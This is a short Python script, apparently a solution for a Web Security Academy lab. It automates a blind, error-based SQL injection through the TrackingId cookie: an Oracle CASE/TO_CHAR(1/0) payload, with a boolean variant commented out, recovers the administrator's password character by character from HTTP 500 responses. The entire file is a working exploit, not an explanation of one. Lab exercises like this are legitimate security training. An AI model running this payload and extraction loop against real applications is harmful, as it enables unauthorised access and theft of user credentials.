
import requests
import string
import time

# Lab configuration
URL = "https://YOUR-LAB-ID.web-security-academy.net/"
TRACKING_ID = "YOUR_TRACKING_ID"
SESSION = "YOUR_SESSION_COOKIE"

PASSWORD_LENGTH = 20
CHARACTERS = string.ascii_lowercase + string.digits

password = ""

for position in range(1, PASSWORD_LENGTH + 1):

    found = False

    for char in CHARACTERS:

        # payload = (
        #     f"{TRACKING_ID}' AND "
        #     f"(SELECT SUBSTRING(password,{position},1) "
        #     f"FROM users WHERE username='administrator')='{char}"
        # )
        payload = (
            f"{TRACKING_ID}'||"
            f"(SELECT CASE WHEN SUBSTR(password,{position},1) ='{char}' THEN TO_CHAR(1/0) ELSE '' "
            f"END FROM users WHERE username='administrator')||'"
        )
# TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
        cookies = {
            "TrackingId": payload,
            "session": SESSION
        }

        try:
            response = requests.get(
                URL,
                cookies=cookies,
                timeout=10
            )

            if response.status_code==500:
                password += char

                print(f"[+] Position {position}: {char}")
                print(f"[+] Password so far: {password}")

                found = True
                break

            time.sleep(0.05)

        except requests.RequestException as error:
            print(f"[-] Request failed: {error}")
            break

    if not found:
        print(f"[-] No character found at position {position}")
        break

print("\n[*] Extracted password:", password)